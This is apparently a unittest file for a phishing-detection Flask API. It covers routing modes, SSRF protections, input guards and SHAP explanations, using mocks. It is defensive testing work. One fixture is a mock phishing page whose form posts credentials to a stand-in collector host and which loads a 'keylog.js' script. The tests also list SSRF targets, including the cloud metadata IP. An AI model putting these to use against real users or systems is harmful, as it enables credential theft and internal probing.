"""Phase 4 integration & security tests for PhishGuard AI production inference router and Flask API.

Covers all routing modes (Case A Combined 55f, Case B URL-Only Fallback 23f, Case C Incomplete DOM),
SSRF protections (localhost, private IP, metadata IP, redirect-to-private-IP), content-type/size guards,
exact 55f/23f feature ordering, percentage probability & threshold contracts, SHAP class-0 direction +
nonfatal failure fallback, zero path disclosure, and url11 rollback/legacy vector compatibility.
All network/HTTP checks use mocks or Flask test client with zero live external requests.
"""

from __future__ import annotations

import json
import os
import socket
import sys
import unittest
from unittest.mock import MagicMock, patch

_HERE = os.path.dirname(os.path.abspath(__file__))
PROJECT_ROOT = os.path.dirname(_HERE)
BACKEND_DIR = os.path.join(PROJECT_ROOT, "backend")
ML_TRAINING_DIR = os.path.join(PROJECT_ROOT, "ml_training")

for _p in (PROJECT_ROOT, BACKEND_DIR, ML_TRAINING_DIR):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import app as flask_app_module  # noqa: E402
from combined_ml.extraction.offline_extractor import COMBINED_CORE_FEATURES  # noqa: E402
from combined_ml.preprocessing.url_utils import URL_DOMAIN_FEATURE_NAMES  # noqa: E402
from website_scanner import scan_and_extract_website  # noqa: E402


RICH_LEGIT_HTML = """<!DOCTYPE html>
<html>
<head>
  <title>Example Portal - Trusted Workspace</title>
  <meta name="description" content="Official portal homepage for Example organization."/>
</head>
<body>
  <header>
    <nav>
      <a href="/about">About</a>
      <a href="/docs">Documentation</a>
      <a href="/contact">Contact</a>
      <a href="https://example.org/status">Status</a>
    </nav>
  </header>
  <main>
    <h1>Welcome to Example Workspace Portal</h1>
    <p>Browse product documentation, release notes, and developer guides safely across our platform.</p>
    <button type="button">Explore Documentation</button>
    <img src="/logo.png" alt="Logo"/>
  </main>
  <script src="/static/app.js"></script>
</body>
</html>"""

RICH_PHISH_HTML = """<!DOCTYPE html>
<html>
<head>
  <title>Urgent Account Verify Password Login Now</title>
  <meta name="description" content="Verify banking credentials immediately."/>
</head>
<body>
  <h1>Urgent Security Alert Verify Account Login Immediately</h1>
  <p>Your banking password has expired. Confirm SSN credit card billing update now or suspended.</p>
  <form action="http://evil-collector.tk/steal.php" method="post">
    <input type="email" name="user"/>
    <input type="password" name="pass"/>
    <input type="hidden" name="token" value="xyz"/>
    <button type="submit">Verify Login</button>
  </form>
  <a href="#">Help</a>
  <a href="http://other-bad.ru/click">Continue</a>
  <iframe src="http://hidden-frame.top/track" width="0" height="0"></iframe>
  <script src="http://cdn-untrusted.xyz/keylog.js"></script>
</body>
</html>"""

EMPTY_SPA_HTML = """<!DOCTYPE html>
<html>
<head><title>App</title></head>
<body><div id="root"></div></body>
</html>"""


def _mock_scan_report(
    url: str,
    *,
    html_extracted: bool = False,
    inspection_status: str = "inaccessible",
    html_text: str | None = None,
) -> dict:
    """Build deterministic website_scanner report via HTML extractor when html_text is supplied."""
    if html_text is not None and html_extracted:
        from bs4 import BeautifulSoup
        from html_extractor import _registrable_domain, extract_html_features
        from combined_ml.extraction.offline_extractor import extract_content_features_from_html
        from urllib.parse import urlparse

        extracted = extract_html_features(html_text, final_url=url, redirect_chain=[])
        reg_dom = _registrable_domain(urlparse(url).hostname or "")
        content_feats = extract_content_features_from_html(
            html_text,
            extracted["page_title"],
            extracted["meta_description"],
            extracted["html_features"]["page_info"],
            reg_dom,
        )
        # Ensure clean BeautifulSoup check doesn't fail on anything
        _ = BeautifulSoup(html_text, "html.parser")
        return {
            "submitted_url": url,
            "normalized_url": url,
            "final_url": url,
            "website_accessible": True,
            "html_extracted": True,
            "inspection_status": "success",
            "status_message": "Mocked HTML extracted successfully.",
            "http_status": 200,
            "content_type": "text/html; charset=utf-8",
            "response_bytes": len(html_text.encode("utf-8")),
            "elapsed_ms": 12,
            "page_title": extracted["page_title"],
            "meta_description": extracted["meta_description"],
            "redirects": {"count": 0, "cross_domain_redirect": False, "chain": []},
            "html_features": extracted["html_features"],
            "content_features": content_feats,
            "feature_explanations": extracted["feature_explanations"],
            "security_indicators": extracted["security_indicators"],
            "indicator_summary": extracted["indicator_summary"],
            "scan_error": None,
            "scan_errors": [],
        }

    return {
        "submitted_url": url,
        "normalized_url": url,
        "final_url": None,
        "website_accessible": False,
        "html_extracted": False,
        "inspection_status": inspection_status,
        "status_message": f"Mocked scan status: {inspection_status}",
        "http_status": None,
        "content_type": None,
        "response_bytes": 0,
        "elapsed_ms": 5,
        "page_title": None,
        "meta_description": None,
        "redirects": {"count": 0, "cross_domain_redirect": False, "chain": []},
        "html_features": None,
        "content_features": None,
        "feature_explanations": [],
        "security_indicators": [],
        "indicator_summary": None,
        "scan_error": inspection_status,
        "scan_errors": [inspection_status],
    }


def _public_getaddrinfo(ip_str: str = "93.184.216.34"):
    def _resolver(host, port, *args, **kwargs):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip_str, int(port or 80)))]

    return _resolver


def _make_stream_response(
    status_code: int = 200,
    headers: dict | None = None,
    chunks: list[bytes] | None = None,
):
    resp = MagicMock()
    resp.status_code = status_code
    resp.headers = headers or {"Content-Type": "text/html; charset=utf-8"}
    resp.encoding = "utf-8"
    resp.raw = MagicMock()
    resp.raw._connection = None
    body_chunks = chunks if chunks is not None else [b"<html><body></body></html>"]
    resp.iter_content = MagicMock(return_value=iter(body_chunks))
    resp.close = MagicMock()
    return resp


class TestPhase4ProductionIntegration(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.client = flask_app_module.app.test_client()

    def _assert_common_contract(self, data: dict):
        required_keys = {
            "submitted_url",
            "predicted_class",
            "predicted_label",
            "phishing_probability",
            "legitimate_probability",
            "model_name",
            "model_version",
            "feature_set",
            "threshold",
            "analysis_mode",
            "html_available",
            "uncertain_incomplete_dom",
            "uncertainty_status",
            "top_contributing_features",
            "shap_explanation_status",
        }
        missing = required_keys - set(data.keys())
        self.assertEqual(missing, set(), f"Missing keys in /predict payload: {missing}")

        p_phish = float(data["phishing_probability"])
        p_legit = float(data["legitimate_probability"])
        self.assertGreaterEqual(p_phish, 0.0)
        self.assertLessEqual(p_phish, 100.0)
        self.assertGreaterEqual(p_legit, 0.0)
        self.assertLessEqual(p_legit, 100.0)
        self.assertAlmostEqual(p_phish + p_legit, 100.0, delta=0.05)

        th_pct = float(data["threshold"]) * 100.0
        expected_class = 0 if p_phish >= th_pct else 1
        self.assertEqual(data["predicted_class"], expected_class)
        self.assertEqual(data["predicted_label"], "Phishing" if expected_class == 0 else "Legitimate")

        # Zero internal filesystem path disclosure
        serialized = json.dumps(data)
        self.assertNotIn("C:\\", serialized)
        self.assertNotIn("c:\\", serialized)
        self.assertNotIn("miniproject code", serialized)
        self.assertNotIn(".pkl", serialized)

    def test_01_startup_models_shap_and_health_privacy(self):
        resp = self.client.get("/health")
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self.assertEqual(data["status"], "ok")
        self.assertEqual(data["pipeline_mode"], "combined_router")
        self.assertTrue(data["router_ready"])
        self.assertTrue(data["combined_model_ready"])
        self.assertTrue(data["fallback_model_ready"])
        self.assertTrue(data["combined_shap_ready"])
        self.assertTrue(data["fallback_shap_ready"])
        self.assertEqual(data["combined_feature_count"], 55)
        self.assertEqual(data["fallback_feature_count"], 23)
        self.assertEqual(data["models_loaded"], 8)

        serialized = json.dumps(data)
        self.assertNotIn("C:\\", serialized)
        self.assertNotIn(".pkl", serialized)
        self.assertNotIn("router_config.json", serialized)

    def test_02_case_a_combined_55f_accessible_html_and_exact_feature_order(self):
        url = "https://example.org/workspace/docs"
        report = _mock_scan_report(url, html_extracted=True, inspection_status="success", html_text=RICH_LEGIT_HTML)
        with patch.object(flask_app_module, "scan_and_extract_website", return_value=report):
            resp = self.client.post("/predict", json={"url": url, "include_html": True})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self._assert_common_contract(data)

        self.assertEqual(data["analysis_mode"], "combined_url_html")
        self.assertEqual(data["feature_set"], "all_55")
        self.assertEqual(data["feature_count"], 55)
        self.assertEqual(data["threshold"], 0.50)
        self.assertTrue(data["html_available"])
        self.assertFalse(data["uncertain_incomplete_dom"])
        self.assertEqual(data["features"], list(COMBINED_CORE_FEATURES))
        self.assertEqual(data["shap_explanation_status"], "success")
        self.assertGreater(len(data["top_contributing_features"]), 0)
        self.assertIn("html_inspection_evidence", data)
        self.assertIsNotNone(data["html_inspection_evidence"]["content_features"])

    def test_03_case_a_phishing_html_shap_class0_direction(self):
        url = "http://secure-verify-paypal-login-alert.tk/account/update.php?session=9981"
        report = _mock_scan_report(url, html_extracted=True, inspection_status="success", html_text=RICH_PHISH_HTML)
        with patch.object(flask_app_module, "scan_and_extract_website", return_value=report):
            resp = self.client.post("/predict", json={"url": url})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self._assert_common_contract(data)

        self.assertEqual(data["analysis_mode"], "combined_url_html")
        self.assertEqual(data["predicted_class"], 0)
        self.assertEqual(data["predicted_label"], "Phishing")
        self.assertEqual(data["shap_explanation_status"], "success")

        top = data["top_contributing_features"]
        self.assertTrue(any(item["shap"] > 0 for item in top))
        for item in top:
            self.assertIn("feature", item)
            self.assertIn("value", item)
            self.assertIn("shap", item)
            self.assertIn("explanation", item)
            if item["shap"] >= 0:
                self.assertEqual(item["direction"], "increases_phishing_risk")
            else:
                self.assertEqual(item["direction"], "decreases_phishing_risk")

    def test_04_case_b_unreachable_or_timeout_uses_url_fallback_23f(self):
        url = "https://unreachable-site-example.org/portal/login"
        report = _mock_scan_report(url, html_extracted=False, inspection_status="timeout")
        with patch.object(flask_app_module, "scan_and_extract_website", return_value=report):
            resp = self.client.post("/predict", json={"url": url})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self._assert_common_contract(data)

        self.assertEqual(data["analysis_mode"], "url_only_fallback")
        self.assertEqual(data["feature_set"], "url_domain_23")
        self.assertEqual(data["feature_count"], 23)
        self.assertEqual(data["threshold"], 0.65)
        self.assertFalse(data["html_available"])
        self.assertFalse(data["uncertain_incomplete_dom"])
        self.assertEqual(data["features"], list(URL_DOMAIN_FEATURE_NAMES))
        self.assertEqual(data["shap_explanation_status"], "success")

    def test_05_case_b_blocked_403_or_500_uses_url_fallback(self):
        url = "https://protected-portal.example/signin"
        report = _mock_scan_report(url, html_extracted=False, inspection_status="inaccessible")
        report["http_status"] = 403
        with patch.object(flask_app_module, "scan_and_extract_website", return_value=report):
            resp = self.client.post("/predict", json={"url": url})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self._assert_common_contract(data)
        self.assertEqual(data["analysis_mode"], "url_only_fallback")
        self.assertEqual(data["threshold"], 0.65)
        self.assertFalse(data["html_available"])

    def test_06_case_c_incomplete_empty_dom_triggers_fallback_and_uncertain_flag(self):
        url = "https://example.org/workspace/docs"
        report = _mock_scan_report(url, html_extracted=True, inspection_status="success", html_text=EMPTY_SPA_HTML)
        with patch.object(flask_app_module, "scan_and_extract_website", return_value=report):
            resp = self.client.post("/predict", json={"url": url})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self._assert_common_contract(data)

        self.assertEqual(data["analysis_mode"], "incomplete_dom_fallback")
        self.assertEqual(data["feature_set"], "url_domain_23")
        self.assertEqual(data["feature_count"], 23)
        self.assertEqual(data["threshold"], 0.65)
        self.assertTrue(data["html_available"])
        self.assertTrue(data["uncertain_incomplete_dom"])
        self.assertEqual(data["uncertainty_status"], "uncertain_incomplete_dom")
        self.assertEqual(data["features"], list(URL_DOMAIN_FEATURE_NAMES))
        # Empty benign SPA page is never classified as phishing solely for missing static DOM nodes
        self.assertEqual(data["predicted_class"], 1)

    def test_07_invalid_urls_rejected_cleanly_400(self):
        for bad_url in ("", "   ", "not-a-valid-url", "ftp://files.example.org/archive", "javascript:alert(1)"):
            resp = self.client.post("/predict", json={"url": bad_url})
            self.assertEqual(resp.status_code, 400, f"Expected 400 for invalid URL {bad_url!r}")
            self.assertIn("error", resp.get_json())

    def test_08_ssrf_localhost_private_and_metadata_ips_blocked_safely(self):
        ssrf_targets = [
            "http://127.0.0.1:8080/admin",
            "http://localhost:5000/health",
            "http://192.168.1.50/router-login",
            "http://169.254.169.254/latest/meta-data/",
        ]
        for target in ssrf_targets:
            with patch("requests.Session.get") as mock_get:
                resp = self.client.post("/predict", json={"url": target})
                mock_get.assert_not_called()
            self.assertEqual(resp.status_code, 200)
            data = resp.get_json()
            self._assert_common_contract(data)
            self.assertEqual(data["analysis_mode"], "url_only_fallback")
            self.assertFalse(data["html_available"])
            self.assertEqual(data["html_inspection_evidence"]["inspection_status"], "blocked")
            self.assertFalse(data["html_inspection_evidence"]["website_accessible"])

    def test_09_ssrf_redirect_to_private_ip_blocked(self):
        redir_resp = _make_stream_response(
            status_code=302,
            headers={"Location": "http://10.0.0.5/internal-admin"},
        )
        mock_session = MagicMock()
        mock_session.get.return_value = redir_resp

        with patch("url_validator.socket.getaddrinfo", side_effect=_public_getaddrinfo("93.184.216.34")):
            report = scan_and_extract_website("https://public-example.org/start", session=mock_session)

        self.assertEqual(report["inspection_status"], "blocked")
        self.assertFalse(report["html_extracted"])
        self.assertEqual(mock_session.get.call_count, 1)

        with patch.object(flask_app_module, "scan_and_extract_website", return_value=report):
            resp = self.client.post("/predict", json={"url": "https://public-example.org/start"})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self.assertEqual(data["analysis_mode"], "url_only_fallback")
        self.assertFalse(data["html_available"])

    def test_10_unsupported_mime_and_oversized_html_handled_safely(self):
        pdf_resp = _make_stream_response(
            status_code=200,
            headers={"Content-Type": "application/pdf"},
            chunks=[b"%PDF-1.5..."],
        )
        sess_pdf = MagicMock()
        sess_pdf.get.return_value = pdf_resp
        with patch("url_validator.socket.getaddrinfo", side_effect=_public_getaddrinfo("93.184.216.34")):
            pdf_report = scan_and_extract_website("https://docs-site.example/doc", session=sess_pdf)
        self.assertEqual(pdf_report["inspection_status"], "unsupported_content")
        self.assertFalse(pdf_report["html_extracted"])

        big_resp = _make_stream_response(
            status_code=200,
            headers={"Content-Type": "text/html"},
            chunks=[b"<html>" + b"A" * 4096],
        )
        sess_big = MagicMock()
        sess_big.get.return_value = big_resp
        with patch("url_validator.socket.getaddrinfo", side_effect=_public_getaddrinfo("93.184.216.34")):
            big_report = scan_and_extract_website(
                "https://huge-site.example/",
                max_bytes=256,
                session=sess_big,
            )
        self.assertEqual(big_report["inspection_status"], "extraction_failed")
        self.assertFalse(big_report["html_extracted"])

        with patch.object(flask_app_module, "scan_and_extract_website", return_value=big_report):
            resp = self.client.post("/predict", json={"url": "https://huge-site.example/"})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self.assertEqual(data["analysis_mode"], "url_only_fallback")
        self.assertFalse(data["html_available"])

    def test_11_nonfatal_shap_failure_still_returns_prediction(self):
        url = "https://example.org/about"
        report = _mock_scan_report(url, html_extracted=True, inspection_status="success", html_text=RICH_LEGIT_HTML)
        broken_explainer = MagicMock()
        broken_explainer.shap_values.side_effect = RuntimeError("simulated shap error")
        with (
            patch.object(flask_app_module, "scan_and_extract_website", return_value=report),
            patch.object(flask_app_module.inference_router, "combined_explainer", broken_explainer),
        ):
            resp = self.client.post("/predict", json={"url": url})
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self.assertEqual(data["analysis_mode"], "combined_url_html")
        self.assertIn(data["predicted_class"], (0, 1))
        self.assertAlmostEqual(
            float(data["phishing_probability"]) + float(data["legitimate_probability"]),
            100.0,
            delta=0.05,
        )
        self.assertEqual(data["shap_explanation_status"], "failed")
        self.assertEqual(data["top_contributing_features"], [])

        # Also verify unavailable explainer returns 'unavailable' cleanly without failing
        with (
            patch.object(flask_app_module, "scan_and_extract_website", return_value=report),
            patch.object(flask_app_module.inference_router, "combined_explainer", None),
        ):
            resp_unavail = self.client.post("/predict", json={"url": url})
        self.assertEqual(resp_unavail.status_code, 200)
        self.assertEqual(resp_unavail.get_json()["shap_explanation_status"], "unavailable")

    def test_12_models_endpoint_and_legacy_11f_compatibility_and_rollback(self):
        models_resp = self.client.get("/models")
        self.assertEqual(models_resp.status_code, 200)
        m_json = models_resp.get_json()
        self.assertEqual(len(m_json["models"]), 8)
        self.assertEqual(len(m_json["production_models"]), 2)
        self.assertEqual(m_json["production_models"][0]["feature_count"], 55)
        self.assertEqual(m_json["production_models"][1]["feature_count"], 23)

        # Direct 11-feature UCI JSON payload backward compatibility
        vec_payload = {feat: 1 for feat in flask_app_module.ACTIVE_FEATURES}
        vec_resp = self.client.post("/predict", json=vec_payload)
        self.assertEqual(vec_resp.status_code, 200)
        v_json = vec_resp.get_json()
        self.assertEqual(v_json["feature_count"], 11)
        self.assertEqual(len(v_json["model_votes"]), 8)
        self.assertAlmostEqual(
            float(v_json["phishing_probability"]) + float(v_json["legitimate_probability"]),
            100.0,
            delta=0.05,
        )

        # Rollback switch via PHISHGUARD_PIPELINE_MODE=url11
        with patch.dict(os.environ, {"PHISHGUARD_PIPELINE_MODE": "url11"}):
            rb_health = self.client.get("/health").get_json()
            self.assertEqual(rb_health["pipeline_mode"], "url11")
            self.assertEqual(rb_health["feature_count"], 11)

            rb_pred = self.client.post("/predict", json={"url": "https://example.com"}).get_json()
            self.assertEqual(rb_pred["pipeline_mode"], "url11")
            self.assertEqual(rb_pred["feature_count"], 11)
            self.assertEqual(rb_pred["analysis_mode"], "legacy_url11")

    def test_13_include_html_false_skips_fetch_and_uses_fallback(self):
        with patch.object(flask_app_module, "scan_and_extract_website") as mock_scan:
            resp = self.client.post("/predict", json={"url": "https://example.com", "include_html": False})
            mock_scan.assert_not_called()
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self._assert_common_contract(data)
        self.assertEqual(data["analysis_mode"], "url_only_fallback")
        self.assertFalse(data["html_available"])
        self.assertEqual(data["feature_count"], 23)


if __name__ == "__main__":
    unittest.main(verbosity=2)
